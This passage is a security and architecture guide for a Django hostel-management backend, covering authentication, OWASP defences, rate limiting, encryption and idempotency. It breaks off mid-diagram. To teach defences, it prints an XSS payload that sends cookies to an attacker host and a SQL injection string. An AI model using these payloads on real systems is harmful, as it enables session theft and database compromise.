# 01 — Backend Engineering Concepts Recap & End-to-End Security Architecture

> **Purpose**: This guide serves both as the **Security & Performance Architecture** for HostelGrid and as a **complete Backend Engineering Refresher** covering Django 6.0/6.1 innovations, why different authentication systems exist, how to build an end-to-end hardened auth pipeline, how to defend against OWASP attacks (CSRF, XSS, SQLi, BOLA/IDOR, DDoS), and how to optimize speed with Redis caching and **Zstandard (`zstd`) / Brotli / GZip** payload compression.

---

## 🚀 1. What Changed in Django 6.0 & 6.1 (vs. Older Django 4.x / 5.x)

Since your previous project (`My-Ai-Doctor-Server`), Django has evolved into the **Django 6.x generation** (requiring **Python 3.12, 3.13, or 3.14**). Here are the game-changing upgrades we leverage directly in HostelGrid:

| Feature | Django 4.x / 5.x (Old Way) | Django 6.0 / 6.1 (New Standard) | How HostelGrid Uses It |
|---|---|---|---|
| **Background Tasks** | Required full Celery + RabbitMQ/Redis setup even for simple background emails. | **Native `django.tasks` Framework (6.0+)**: Built-in `@task` decorator and queue contract (`task.enqueue()`). | Used to asynchronously send **Resident Welcome & Password Emails** the instant a Warden adds a resident's email. |
| **Content Security Policy (CSP)** | Required third-party `django-csp` package. | **Native `ContentSecurityPolicyMiddleware` (6.0+)**: Built-in `SECURE_CSP` settings and `{{ csp_nonce }}` template tag. | Blocks unauthorized inline scripts and XSS across Super Admin, Owner, Resident, and Staff web portals. |
| **Template Partials** | Required splitting every tiny UI card into separate `.html` files or installing `django-template-partials`. | **Native `{% partialdef %}` & `{% partial %}` (6.0+)**: Render inline named fragments via `render(request, "dashboard.html#hostel_card")`. | Powers instant **HTMX + Tailwind** partial updates when an Owner switches between their 4 hostels. |
| **N+1 Query Prevention** | Manual `select_related()` / `prefetch_related()` everywhere; easy to miss a nested relationship. | **`QuerySet.fetch_mode()` (6.1+)**: `FETCH_PEERS` automatically batch-fetches related objects across all rows in a QuerySet; `FETCH_RAISE` blocks accidental lazy queries. | Prevents N+1 slowdowns when an Owner loads 4 Hostels $\times$ 50 Rooms $\times$ 200 Beds $\times$ Dues in one dashboard. |
| **Database-Level Cascades** | Django emulated `on_delete=models.CASCADE` in Python memory (loading all child IDs first). | **`models.DB_CASCADE` / `DB_SET_NULL` (6.1+)**: Delegates cascade deletion directly to PostgreSQL `ON DELETE CASCADE`. | Faster, atomic database-enforced foreign key integrity. |
| **Unified Email Delivery** | Single global `EMAIL_BACKEND` setting. | **`MAILERS` Dictionary Setting (6.1+)**: Configure multiple named mailers (transactional vs. bulk/fallback) natively. | Clean separation between critical auth OTP/password emails and general notifications. |

---

## 🔐 2. Authentication Systems Recap: Why Different Auth Types Exist

A common backend question is: **"Why don't we use one single authentication mechanism everywhere?"**
Different clients (Web Browsers vs. Mobile Apps vs. Third-Party Servers) have fundamentally different storage models, threat surfaces, and network behaviors.

### 2.1 Comparison of the 4 Core Authentication Paradigms

| Auth Mechanism | How It Works | Best Used For | Pros | Cons / Risks |
|---|---|---|---|---|
| **1. Stateful Session + Cookie** | Server creates a row in DB/Redis (`session_id`), sends it in an `HttpOnly, Secure, SameSite` cookie. Browser attaches it automatically on every request. | **Server-Rendered Web Portals** (Django Templates, HTMX, Unfold Admin). | • Instant 1-click revocation on server.<br/>• Immune to JS theft (`HttpOnly`).<br/>• Tiny cookie size (~64 bytes). | • Requires **CSRF protection**.<br/>• Painful to manage on native mobile apps (no native browser cookie jar). |
| **2. Stateless JWT (JSON Web Token)** | Server signs a JSON payload (`user_id`, `role`, `exp`, `jti`) with a secret/private key. Client stores token and sends `Authorization: Bearer <token>`. | **Mobile Apps (Flutter)** & Cross-Domain APIs. | • Works seamlessly on Android/iOS.<br/>• Carries role/claims inside token.<br/>• No cookie/CSRF issues. | • Cannot revoke a pure stateless JWT before expiry **unless paired with Short TTL + Refresh Rotation + Blacklist**. |
| **3. OAuth2 / OpenID Connect (OIDC)** | Delegated authorization protocol where an external Identity Provider (Google, Apple, Auth0) authenticates the user and issues tokens. | **"Sign in with Google/Apple"** or third-party app integrations. | • Users don't need a new password.<br/>• Offloads MFA to Google/Apple. | • Overkill when accounts are provisioned internally by Super Admin or Warden. |
| **4. API Keys / HMAC Signatures** | Long-lived secret key + HMAC-SHA256 request body signature (`X-Signature` + timestamp). | **Server-to-Server Webhooks** (Razorpay, Stripe, WhatsApp API). | • Verifies both sender identity and payload integrity. | • Never safe to embed inside a mobile app binary or browser. |

---

### 2.2 HostelGrid's End-to-End **Hybrid Authentication Architecture**

Because HostelGrid serves **two distinct client surfaces**—(1) the **Flutter Mobile App** for Wardens and (2) **Django Template + Tailwind Web Portals** for Super Admin, Multi-Hostel Owners, Residents, and Staff—we implement a **Hybrid Dual-Auth Architecture** backed by a single unified `CustomUser` model:

```mermaid
flowchart TD
    subgraph Clients["Client Surfaces"]
        Flutter["📱 Warden Flutter App<br/>(Android / iOS)"]
        Browser["🌐 Web Portals (Tailwind + HTMX)<br/>Super Admin • Owner • Resident • Staff"]
    end

    subgraph AuthLayer["Django 6.1 Hybrid Auth Layer (apps/authentication)"]
        JWTAuth["🔑 Hardened JWT Pipeline<br/>• 15-min Access Token (Memory)<br/>• 7-day Rotating Refresh Token (FlutterSecureStorage)<br/>• Token Family Replay Detection<br/>• Redis JTI Blacklist"]
        SessionAuth["🍪 Hardened Session Pipeline<br/>• Redis-backed Session Store<br/>• HttpOnly + Secure + SameSite=Lax Cookie<br/>• CSRF Token Validation<br/>• TOTP MFA for Super Admin"]
    end

    subgraph Core["Shared Identity & RBAC Core"]
        UserDB[("PostgreSQL: CustomUser<br/>• Argon2id Password Hash<br/>• Role + Django Groups<br/>• token_version (Global Kill Switch)")]
        RedisStore[("Redis 8<br/>• Active Sessions<br/>• Blacklisted JWT JTIs<br/>• Login Rate Limit Counters")]
    end

    Flutter -->|"Authorization: Bearer <JWT>"| JWTAuth
    Browser -->|"Cookie: sessionid + X-CSRFToken"| SessionAuth
    JWTAuth --> UserDB
    JWTAuth --> RedisStore
    SessionAuth --> UserDB
    SessionAuth --> RedisStore
```

#### How We Make JWT 100% Revocable & Secure (Solving the Classic JWT Flaw)
Standard JWTs have a famous flaw: if a Warden's phone is stolen or the Super Admin suspends a Warden, a purely stateless JWT remains valid until it expires. We solve this with **4 interlocking controls**:
1. **Short-Lived Access Token (`15 minutes`)**: Kept only in Flutter RAM (never written to plain disk).
2. **Rotating Refresh Token (`7 days`) in `FlutterSecureStorage` (Android Keystore)**: Every time the 15-minute access token expires, `/api/v1/auth/refresh/` issues a **brand-new refresh token** and immediately **blacklists the old refresh token's `jti`**.
3. **Refresh Token Reuse Detection**: If an attacker steals an old refresh token and tries to use it after the legitimate phone already rotated it, the backend detects that a blacklisted token from that `token_family` was replayed and **immediately revokes the entire session family**.
4. **`user.token_version` Instant Kill Switch**: The `CustomUser` table has an integer field `token_version` (default `1`). Whenever a user changes their password, logs out of all devices, or is deactivated by Super Admin, `token_version` increments (`+1`) and is cached in Redis. Any JWT whose `token_version` claim does not match is rejected immediately in `< 1 ms`.

---

### 2.3 Sequence Diagram: Warden Admits Resident $\rightarrow$ Automated Email Onboarding

One of your core requirements is: **when a Warden creates a Resident (or adds their email address), the Resident automatically receives an email with their login credentials / password setup link**. Here is the exact end-to-end flow:

```mermaid
sequenceDiagram
    autonumber
    actor Warden as 📱 Warden (Flutter App)
    participant API as ⚙️ Django 6.1 API (ResidentAdmissionService)
    participant DB as 🗄️ PostgreSQL 17
    participant Task as ⚡ Django 6.0 Background Task (django.tasks)
    participant Mail as 📧 SMTP / Transactional Mailer
    actor Resident as 🛏️ Resident (Email & Web Portal)

    Warden->>API: POST /api/v1/properties/{id}/residents/<br/>(name, phone, email, room_id, bed_id, rent) + JWT
    API->>DB: BEGIN TRANSACTION
    API->>DB: 1. Lock Bed row (SELECT ... FOR UPDATE) & mark 'occupied'
    API->>DB: 2. Create CustomUser(email, role='RESIDENT', must_change_password=True)<br/>with Argon2 hash of temporary password
    API->>DB: 3. Create Resident record linked to CustomUser & Bed
    API->>DB: 4. Create initial Due (Rent + Security Deposit) & UserLog
    API->>DB: 5. Create signed PasswordResetToken (24h expiry)
    API->>DB: COMMIT TRANSACTION (registers transaction.on_commit hook)
    API-->>Warden: 201 Created (Compressed JSON via zstd)

    Note over API,Task: Runs ONLY after DB transaction commits safely
    API->>Task: send_resident_welcome_email.enqueue(resident_id, token_id)
    Task->>Mail: Render HTML Email Template (Hostel Name, Room/Bed, Temp Password + One-Click Set Password Link)
    Mail-->>Resident: Delivers Welcome Email
    Resident->>API: Clicks Link / Logs into Resident Portal (HTTPS + Session/CSRF)
    API->>Resident: Forces First-Time Password Change -> Redirects to Resident Dashboard
```

---

## 🛡️ 3. The 7-Layer Defense-in-Depth Security Architecture

Never rely on a single security check. Professional backends use **Defense in Depth**—if one layer is bypassed, the next layer catches the attack:

```mermaid
flowchart TD
    Req["🌐 Incoming Client Request (Mobile or Web)"]
    L1["Layer 1: Cloudflare Edge & Tunnel<br/>DDoS mitigation, WAF rules, TLS 1.3 termination, zero exposed VPS ports"]
    L2["Layer 2: Nginx Reverse Proxy<br/>Connection/IP burst rate limiting, request body size cap (10MB), security headers"]
    L3["Layer 3: Django Security & CSP Middleware<br/>HTTPS/HSTS, CSRF verification, Native Django 6.0 Content-Security-Policy (CSP)"]
    L4["Layer 4: Authentication & Redis Rate Throttling<br/>JWT / Session verification, token_version check, per-user/IP Redis Lua throttles"]
    L5["Layer 5: RBAC + Object-Level Tenant Isolation (BOLA Defense)<br/>RolePermission + PropertyMembership scope check (SuperAdmin / Owner / Warden / Resident / Staff)"]
    L6["Layer 6: Serializer Input Validation & Sanitization<br/>Strict field allowlists (no mass assignment), nh3 HTML stripping, integer paise bounds"]
    L7["Layer 7: Parameterized ORM + PostgreSQL RLS<br/>100% bound SQL parameters (zero SQLi) + DB-level Row-Level Security & constraints"]

    Req --> L1 --> L2 --> L3 --> L4 --> L5 --> L6 --> L7
```

---

### 3.1 Deep Dive into Specific Attack Vectors & Our Exact Defenses

#### 1. **CSRF (Cross-Site Request Forgery)**
- **What is the attack?** When a user logs into a website using cookies, their browser automatically sends that cookie on every request to that domain. If a logged-in Super Admin or Owner visits a malicious website (`evil.com`) that contains a hidden form submitting a `POST` request to `https://hostelgrid.com/portal/users/delete/`, the browser would attach the session cookie unless CSRF protection stops it.
- **How we block it 100%:**
  1. **`SESSION_COOKIE_SAMESITE = 'Lax'` & `CSRF_COOKIE_SAMESITE = 'Lax'`**: Blocks cross-origin `POST`/`PUT`/`DELETE` requests from sending cookies automatically.
  2. **`CsrfViewMiddleware`**: Every Django Template form (`{% csrf_token %}`) and every HTMX request (`hx-headers='{"X-CSRFToken": "{{ csrf_token }}"}'`) must present a cryptographic CSRF token tied to the user's session.
  3. **Prefix Hardening in Production**: Use `__Host-sessionid` and `__Host-csrftoken` (`CSRF_COOKIE_SECURE = True`, `SESSION_COOKIE_HTTPONLY = True`).
  4. **Why Mobile JWT doesn't suffer from CSRF**: The Flutter app sends `Authorization: Bearer <token>` explicitly from Dart memory—browsers cannot automatically attach custom `Authorization` headers across origins.

#### 2. **XSS (Cross-Site Scripting)**
- **What is the attack?** An attacker submits malicious JavaScript (e.g., `<script>fetch('https://attacker.com?c='+document.cookie)</script>`) inside a Resident's `notes`, `permanent_address`, or an `Incident` description. When the Warden or Owner views that page, the script executes in their browser.
- **How we block it 100%:**
  1. **Django Template Auto-Escaping**: Never use `|safe` or `mark_safe()` on user-entered fields. Django automatically converts `<script>` into harmless `&lt;script&gt;`.
  2. **Safe Data Passing to JS**: When passing backend data into JavaScript (for charts in the Owner dashboard), always use Django's built-in `{{ data|json_script:"chart-data" }}` filter instead of inline `const data = {{ data }};`.
  3. **Input Sanitization (`nh3`)**: Any text field that permits basic formatting is stripped of all executable tags at the serializer boundary using Rust-based `nh3` (the modern replacement for `bleach`).
  4. **Django 6.0 Native Content Security Policy (`ContentSecurityPolicyMiddleware`)**:
     ```python
     # core/settings/base.py (Django 6.0+)
     from django.utils.csp import CSP

     SECURE_CSP = {
         "default-src": [CSP.SELF],
         "script-src": [CSP.SELF, CSP.NONCE],  # Only scripts with per-request cryptographic nonce can run!
         "style-src": [CSP.SELF, CSP.NONCE],
         "img-src": [CSP.SELF, "data:", "https:"],
         "frame-ancestors": [CSP.NONE],        # Blocks Clickjacking completely
         "base-uri": [CSP.SELF],
         "form-action": [CSP.SELF],
     }
     ```
     Even if an attacker somehow injected a `<script>` tag, the browser refuses to execute it because it lacks the per-request `{{ csp_nonce }}`!

#### 3. **SQL Injection (SQLi)**
- **What is the attack?** Concatenating user input into SQL strings (e.g., `f"SELECT * FROM residents WHERE phone = '{phone}'"`), allowing input like `' OR '1'='1` to dump or drop tables.
- **How we block it 100%:**
  1. **100% Parameterized Queries via Django ORM & `psycopg` (v3)**: Standard ORM calls (`Resident.objects.filter(phone=phone)`) send the SQL query template and the parameter values separately over the PostgreSQL wire protocol. The database never interprets user data as SQL commands.
  2. **Strict Ban on Unbound SQL**: `.extra()`, unparameterized `.raw()`, and string-interpolated `RawSQL()` are banned and checked by `ruff` (`S608` bandit rule) in CI.
  3. **Ordering & Filtering Allowlists**: Dynamic sorting (`?ordering=...`) and filtering use `django-filter` with explicit `OrderingFilter(fields=['admission_date', 'name', 'balance_due'])` so users cannot probe private columns via ORM field lookups (like `?resident__user__password__startswith=...`).

#### 4. **BOLA / IDOR (Broken Object-Level Authorization)**
- **What is the attack?** Warden A (assigned to Hostel #1) changes the UUID in the URL `/api/v1/properties/<hostel-2-uuid>/residents/` to read or modify Hostel #2's residents.
- **How we block it 100% (`ScopedQuerysetMixin`)**:
  Every single ViewSet and Template View inherits from `TenantScopedQuerysetMixin`, which filters the base QuerySet **before** object lookup (`get_object()`):
  ```python
  class TenantScopedQuerysetMixin:
      def get_queryset(self):
          qs = super().get_queryset()
          user = self.request.user
          if user.role == CustomUser.Role.SUPER_ADMIN:
              return qs
          if user.role == CustomUser.Role.OWNER:
              return qs.filter(property__owner_user=user)
          if user.role == CustomUser.Role.WARDEN:
              return qs.filter(property__warden_assignments__warden_user=user,
                               property__warden_assignments__is_active=True)
          if user.role == CustomUser.Role.RESIDENT:
              return qs.filter(resident__user=user)
          return qs.none()  # Default-deny!
  ```
  If Warden A requests Hostel #2's resident, `get_queryset()` excludes Hostel #2 automatically and returns `404 Not Found` (preventing even UUID existence enumeration).

#### 5. **Mass Assignment Prevention**
- **What is the attack?** A user sends `{"name": "Ravi", "role": "SUPER_ADMIN", "balance_due": 0}` in a `PATCH` request hoping the serializer blindly updates all model fields.
- **How we block it 100%:**
  - `fields = '__all__'` is **strictly forbidden** in all DRF Serializers and Django ModelForms.
  - Every serializer defines explicit `fields = [...]` and `read_only_fields = [...]` (mirroring the clean serializer separation in `My-Ai-Doctor-Server`).
  - Financial fields (`balance_due`, `paid_date`, `status`) can only be mutated via dedicated domain service methods (`BillingService.record_payment()`), never via generic profile `PATCH`.

---

## ⚡ 4. Rate Limiting & Caching Strategy (Redis 8)

### 4.1 Multi-Layer Rate Limiting (`throttles.py`)
To protect the Hostinger VPS from credential stuffing, brute-force OTP guessing, and scraping, we enforce rate limits at **two levels** (Nginx Edge + Django/Redis Application Layer):

| Endpoint Scope | Throttle Class | Rate Limit | Lockout / Response |
|---|---|---|---|
| **Login & Password Reset** (`/api/v1/auth/login/`, `/portal/login/`) | `AuthLoginRateThrottle` + `django-axes` | `5 attempts / min / IP` & `10 / 15 min / email` | `429 Too Many Requests` + `Retry-After` header + 15-min account cooldown |
| **Token Refresh** (`/api/v1/auth/refresh/`) | `TokenRefreshRateThrottle` | `30 requests / min / user` | `429 Too Many Requests` |
| **Warden Write Operations** (`POST`/`PATCH` admissions, dues) | `WardenWriteRateThrottle` | `60 requests / min / warden` | `429 Too Many Requests` |
| **Warden / Owner Read Operations** (`GET` lists, dashboards) | `AuthenticatedReadRateThrottle` | `180 requests / min / user` | `429 Too Many Requests` |
| **Initial Device SQLite Import** (`/api/v1/sync/bootstrap/`) | `BulkImportRateThrottle` | `3 imports / hour / property` | `429 Too Many Requests` |

### 4.2 Smart Redis Caching + Django 6.1 `fetch_mode`
1. **Database Query Efficiency First (`fetch_mode(models.FETCH_PEERS)`)**:
   In Django 6.1, chaining `.fetch_mode(models.FETCH_PEERS)` on Owner and Warden QuerySets guarantees that accessing related `room`, `bed`, `resident`, and `dues` never triggers an N+1 query loop.
2. **Versioned Tenant Cache Keys in Redis**:
   Each `Property` stores a lightweight cache generation counter in Redis (`hostelgrid:prop:{property_id}:v`).
   - **Cached Views**:
     - Owner Multi-Hostel Summary Rollup (`TTL: 60s`)
     - Property Room & Bed Availability Matrix (`TTL: 30s`)
   - **Instant Invalidation**: Whenever `AdmissionService`, `BillingService`, or `CheckoutService` commits a write on `property_id`, a `transaction.on_commit` hook increments `INCR hostelgrid:prop:{property_id}:v`. Stale keys are never served!

---

## 📦 5. Decreasing JSON Payload Size: Zstandard (`zstd`), Brotli & GZip Compression

You specifically highlighted **reducing JSON payload sizes using Z-zip / modern compression tools** for faster and easier responses on mobile and web.

### 5.1 Why `zstd` (Zstandard) + `Brotli` + `GZip` is a Massive Win
When a Warden syncs 200 beds, 200 residents, and 600 dues records—or an Owner loads 4 hostels—a raw JSON response is typically **180 KB – 350 KB**.Because JSON contains highly repetitive field names (`"resident_name"`, `"room_number"`, `"bed_label"`, `"monthly_rent"`, `"status"`), modern dictionary-based compressors achieve dramatic shrinkage:

| Compression Algorithm | Typical 250 KB JSON Size After Compression | Compression Speed | Supported By |
|---|---|---|---|
| **Uncompressed JSON** | `250 KB` (100%) | — | All |
| **GZip (`gzip`)** | `~42 KB` (**83% smaller**) | Fast | Universal (All browsers, Android/iOS `HttpClient`, Dio) |
| **Brotli (`br`)** | `~29 KB` (**88% smaller**) | Medium-Fast | All modern browsers (Chrome/Safari/Firefox) + Dio |
| **Zstandard (`zstd`)** *(Created by Meta; native in Python 3.14 RFC 8878)* | `~26 KB` (**89% smaller**) | **4x–5x Faster than GZip & Brotli!** | Modern Chrome/Edge/Firefox + `django-compression-middleware` + Flutter `zstd` |

### 5.2 How We Implement Triple-Algorithm Compression (`zstd`, `br`, `gzip`)

1. **Django Layer (`django-compression-middleware`)**:
   We add `compression_middleware.middleware.CompressionMiddleware` at the top of `MIDDLEWARE` in `core/settings/base.py`:
   ```python
   MIDDLEWARE = [
       "django.middleware.security.SecurityMiddleware",
       "compression_middleware.middleware.CompressionMiddleware",  # Negotiates zstd, br, gzip automatically!
       "whitenoise.middleware.WhiteNoiseMiddleware",
       ...
   ]
   ```
   - Inspects the client's `Accept-Encoding: zstd, br, gzip` header.
   - Automatically selects **`zstd`** first (if supported), then **`br` (Brotli)**, then **`gzip`**.
   - Only compresses responses `>= 512 bytes` (skipping tiny `204 No Content` responses).
   - Safe against BREACH/CRIME attacks via Django's masked CSRF tokens.

2. **JSON Minification in DRF**:
   In production (`DEBUG = False`), we configure DRF's `JSONRenderer` (or `drf_orjson_renderer` / `CompactJSONRenderer`) with `separators=(',', ':')` to strip all unnecessary whitespace before compression.

3. **Flutter Mobile App (`Dio` Client)**:
   - By default, Dart's `HttpClient` / `Dio` sends `Accept-Encoding: gzip` and transparently decompresses GZip responses in native C++ code with zero extra lines.
   - Adding the `dio` Brotli/Zstd transformer allows Flutter to negotiate `Accept-Encoding: zstd, br, gzip`, cutting mobile sync times on 4G connections by **3x–5x**!

---

## 🔒 6. Hardened Security, IP Intelligence, Granular RBAC & Encryption Architecture (Adapted from `InstaEMI-FullStack`)

Based on our security review of `InstaEMI-FullStack`, we incorporate **6 enterprise security subsystems** directly into HostelGrid's Django 6.1 backend starting in **Days 1–4**:

### 6.1 Client IP Resolution, Device Fingerprinting & Session Lifecycle (`apps/authentication/session_tracking.py`)
1. **Trusted Proxy & Cloudflare Tunnel IP Extraction (`extract_client_ip(request)`)**:
   - Extracts the true client IP in strict priority order:
     1. `HTTP_CF_CONNECTING_IP` (Cloudflare Tunnel / Edge header — authoritative in production)
     2. `HTTP_X_FORWARDED_FOR` (first comma-separated IP from Nginx reverse proxy)
     3. `HTTP_X_REAL_IP`
     4. `REMOTE_ADDR`
2. **Zero-Dependency User-Agent & Bot Detector (`parse_user_agent(ua_string)`)**:
   - Extracts `browser`, `browser_version`, `os`, `os_version`, `device` (`Mobile` / `Tablet` / `Desktop`), `device_vendor`, `device_model`, `is_mobile`, and `is_bot` (blocks or flags automated scrapers/headless browsers matching `bot|crawler|spider|scraper|curl|wget|python-requests|headless|playwright|puppeteer|selenium`).
3. **Database-Backed `UserSession` Ledger & Geo-IP Enrichment**:
   - Every login (JWT or Web Session) creates a `UserSession` row storing:
     - `session_token` (`sid` embedded in JWT claims and Django session), `session_version` (`sv` matched against `CustomUser.token_version`)
     - `ip_address`, `user_agent`, `accept_language`, `referer`, parsed UA fields (`browser`, `os`, `device`, `is_mobile`, `is_bot`)
     - `country`, `region`, `city`, `timezone` (populated asynchronously via Django 6.0 `@task` Geo-IP lookup for public IPs)
     - `login_at`, `last_activity_at` (throttled 60-second heartbeat update), `logout_at`, `duration_sec`, `is_active`, and `terminated_reason` (`logout`, `forced_by_new_login`, `idle_timeout`, `concurrency_cap`, `admin_revoked`, `ip_mismatch`).
4. **Suspicious Login Anomaly Detection (`detect_login_anomaly(user, ip, ua_info)`)**:
   - Compares every successful login's `(ip_address, browser, os)` against the user's last 30 `UserSession` rows.
   - If a `new_ip`, `new_browser`, or `new_os` is detected after baseline history exists, automatically writes a `SUSPICIOUS_LOGIN` event to `AuditLog` (with `known_ips`, `new_ip`, `new_browser`, `new_os`) and enqueues a security alert email for `SUPER_ADMIN`.
5. **Session Policy & Single-Session Enforcement (`SessionPolicy`)**:
   - Configurable `idle_timeout_minutes` (`15 min` for `SUPER_ADMIN`, `30 min` for Web Portals) and `max_concurrent_sessions` (`1` active device for `WARDEN`, `2` for `SUPER_ADMIN`).
   - Optional **IP Allowlist (`allowed_ips`)** on `CustomUser` for `SUPER_ADMIN` accounts.

---

### 6.2 Dual-Layer Brute-Force Lockout, Password History & Mandatory `SUPER_ADMIN` MFA
1. **Dual-Layer Brute-Force Protection**:
   - **Layer 1 (Redis Rate Bucket)**: Per-IP (`ip:<ip>:5/min`) and per-Email (`email:<email>:8/15min`) rate limits before hitting heavy Argon2id verification.
   - **Layer 2 (Persistent DB Account Lockout on `CustomUser`)**: Tracks `failed_login_attempts` and `locked_until`. After **5 consecutive failed password or MFA attempts**, locks the account in PostgreSQL for **30 minutes** (surviving Redis flushes or container restarts) and logs `ACCOUNT_LOCKED`.
2. **Password Complexity, 90-Day Expiry & Last-4 Password History**:
   - Enforces min 12 characters with at least 3 character classes (uppercase, lowercase, digit, special character).
   - Stores the **last 4 Argon2id password hashes** in `CustomUser.password_history` (`JSONField`) to prevent password reuse on reset/rotation.
   - Tracks `password_changed_at` (90-day rotation check for `SUPER_ADMIN`) and `must_change_password`.
3. **Mandatory 2-Step `SUPER_ADMIN` MFA (`Email OTP + TOTP + 8 Hashed Backup Codes`)**:
   - **Step 1 (`POST /api/v1/auth/login/`)**: Verifies Email + Password + Lockout $\rightarrow$ returns `mfa_required: true` + 5-minute single-use `ephemeral_mfa_token` bound to `(user_id, client_ip, user_agent_hash)` (never issues JWT or session cookie in Step 1).
   - **Step 2 (`POST /api/v1/auth/mfa/verify/`)**: Verifies 6-digit **Email OTP** (or **TOTP Authenticator code** decrypted from AES-256-GCM `mfa_secret` with $\pm 1$ 30s window) OR one of **8 single-use SHA-256 hashed backup codes** (`mfa_backup_codes` / `mfa_used_backup_codes`). Separate MFA brute-force counter locks MFA verification for 15 minutes after 5 failed code attempts.

---

### 6.3 Granular 3-Tier RBAC Permission Engine (`Role` $\rightarrow$ `RolePermission` $\rightarrow$ `UserPermissionOverride`)
Adapted from `InstaEMI-FullStack/lib/rbac/`, we pair role hierarchy levels (`SUPER_ADMIN=100`, `OWNER=80`, `WARDEN=60`, `STAFF=40`, `RESIDENT=10`) with fine-grained `module:action` permissions and per-user overrides:
- **Permission Modules (`PermissionModule`)**: `properties`, `wardens`, `rooms`, `beds`, `residents`, `dues`, `user_logs`, `audit`, `sessions`, `users`, `reports`, `settings`, `organizations` (Enterprise Day 7).
- **Permission Actions (`PermissionAction`)**: `view`, `create`, `edit`, `delete`, `assign`, `approve`, `reject`, `discount`, `export`, `revoke`.
- **3-Tier Resolution Order (`check_permission(user, module, action)`)**:
  1. Verify `user.is_active` and `locked_until` is null/expired.
  2. Check **`UserPermissionOverride(user, permission)`**: If an explicit override row exists for this user, return `override.granted` (`True` grants an extra capability like `dues:discount` to a senior Warden; `False` revokes a default capability like `residents:export` from a restricted Warden).
  3. Check **`RolePermission(role, permission)`**: Return whether the user's primary role includes `module:action`.
  4. Apply **`TenantScopedQuerysetMixin`**: Even with `residents:view`, a `WARDEN` only sees rows where `property_id` is in their active `WardenAssignment` set.

---

### 6.4 Field-Level PII Encryption (`AES-256-GCM` + Blind Index `HMAC-SHA256`) & Hybrid Encryption (`apps/common/crypto/`)
1. **Authenticated Field Encryption at Rest (`encrypt_pii` / `decrypt_pii`)**:
   - Uses a 32-byte master key (`PII_ENCRYPTION_KEY`), 12-byte cryptographic random IV (`os.urandom(12)`), and 16-byte AES-256-GCM authentication tag, encoded as `v{key_version}:base64(iv || tag || ciphertext)`.
   - Encrypts sensitive columns at rest: `CustomUser.mfa_secret`, `Resident.guardian_phone`, and `Resident.kyc_document_number` (Aadhaar/PAN/Passport when stored).
2. **Deterministic Blind Index for $O(1)$ Encrypted Search (`search_hash_pii`)**:
   - Because AES-256-GCM uses a random IV per write, two identical phone numbers or IDs produce different ciphertexts.
   - To allow exact-match lookups without decrypting the table, we derive a dedicated search key via `HMAC-SHA256(master_key, b"hostelgrid-pii-search-hmac-v1")` and store `HMAC-SHA256(normalized_value)` in an indexed `*_search_hash` column.
3. **Hybrid RSA-OAEP-256 + AES-256-GCM Payload Envelope (`hybrid_encrypt` / `hybrid_decrypt`)**:
   - For high-sensitivity payload exchanges (e.g., encrypted KYC submission or sensitive export bundles), generates an ephemeral 256-bit AES-GCM session key, encrypts the JSON payload with AES-256-GCM, and wraps the AES session key with the server's **RSA-2048/4096 OAEP-SHA256 public key** (`{encrypted_key, iv, tag, ciphertext}`).

---

### 6.5 Tamper-Evident Hash-Chained `AuditLog`, Automatic PII Scrubbing & Telemetry (`apps/audit/`)
1. **Cryptographic SHA-256 Hash Chain (`seq`, `prev_hash`, `hash`)**:
   - Inspired by `InstaEMI-FullStack/lib/audit.ts`, every `AuditLog` write acquires a transaction-level PostgreSQL advisory lock (`SELECT pg_advisory_xact_lock(948271)`) so `seq` (`BIGINT UNIQUE`) is strictly sequential.
   - Computes:
     $$\text{hash} = \text{SHA256}(\text{seq} \mathbin{\Vert} \text{actor\_user\_id} \mathbin{\Vert} \text{action} \mathbin{\Vert} \text{module} \mathbin{\Vert} \text{entity\_id} \mathbin{\Vert} \text{entity\_type} \mathbin{\Vert} \text{old\_value} \mathbin{\Vert} \text{new\_value} \mathbin{\Vert} \text{ip\_address} \mathbin{\Vert} \text{user\_agent} \mathbin{\Vert} \text{created\_at} \mathbin{\Vert} \text{prev\_hash})$$
   - If any attacker or rogue DBA modifies or deletes an historical `AuditLog` row in PostgreSQL, `GET /api/v1/admin/audit-logs/verify/` immediately detects the broken hash link and reports the exact tampered `seq`!
2. **Automatic PII Scrubbing (`scrub_pii`)**:
   - Before persisting `old_value`, `new_value`, `description`, or error stack traces into `AuditLog`, `ApiRequestLog`, or `ErrorLog`, regex scrubbers mask Aadhaar (`XXXX XXXX 1234`), PAN (`AB****1234F`), passwords/OTPs/tokens (`[REDACTED]`), and raw secrets.
3. **Request Correlation & Telemetry (`ApiRequestLog` & `ErrorLog`)**:
   - `RequestCorrelationMiddleware` attaches a UUIDv4 `X-Request-ID` to every request/response, logs `ip_address`, `user_agent`, `session_id`, `method`, `path`, `status_code`, and `response_time_ms`, and ensures all API responses follow a consistent envelope.

---

## 🔁 7. Universal `POST` Idempotency Architecture (Preventing Double Writes & Duplicate Payments)

### 7.1 What Is Idempotency & Why Every `POST` Needs It
In HTTP (RFC 9110), `GET`, `PUT`, and `DELETE` are naturally idempotent, whereas **`POST` is NOT idempotent by default**.
In HostelGrid, a Warden operating in a concrete hostel basement with unstable 4G may tap **"Collect ₹8,000 Rent"**, **"Admit Resident"**, or **"Create Room 101"**. If the server commits the database transaction but the mobile connection drops before the `201 Created` response reaches the phone, the Flutter app (or user) retries the `POST` request.
- **Without `POST` Idempotency**: The resident is charged twice, two duplicate `Due` receipts are created, or a double bed-allocation error occurs.
- **With Our `Idempotency-Key` Engine**: Every `POST` endpoint (`admissions`, `dues/collect`, `dues/custom`, `rooms`, `beds/hold`, `incidents`, `user-logs`, `super-admin/properties`, `super-admin/wardens`, `sync/bootstrap`) is 100% idempotent!

### 7.2 `Idempotency-Key` Lifecycle & State Machine (`apps/common/idempotency/`)

```mermaid
sequenceDiagram
    autonumber
    actor Client as 📱 Warden Flutter App / Web Portal
    participant MW as 🛡️ IdempotencyMiddleware / @idempotent_post
    participant Redis as ⚡ Redis Fast Lock (SET NX EX 60)
    participant DB as 🐘 PostgreSQL (IdempotencyRecord)
    participant View as ⚙️ Domain Service (@transaction.atomic)

    Client->>MW: POST /api/v1/dues/{id}/collect/<br/>Header: Idempotency-Key: 9b1deb4d-...
    MW->>MW: Compute request_hash = SHA256(user_id | prop_id | method | path | canonical_json(body))
    MW->>DB: Lookup IdempotencyRecord(user_id, property_id, key)
    alt Record exists & status == COMPLETED
        alt request_hash matches stored hash
            MW-->>Client: Return cached status + response_body<br/>(Header: X-Idempotent-Replayed: true)
        else request_hash != stored hash (Payload Tampered / Key Reused!)
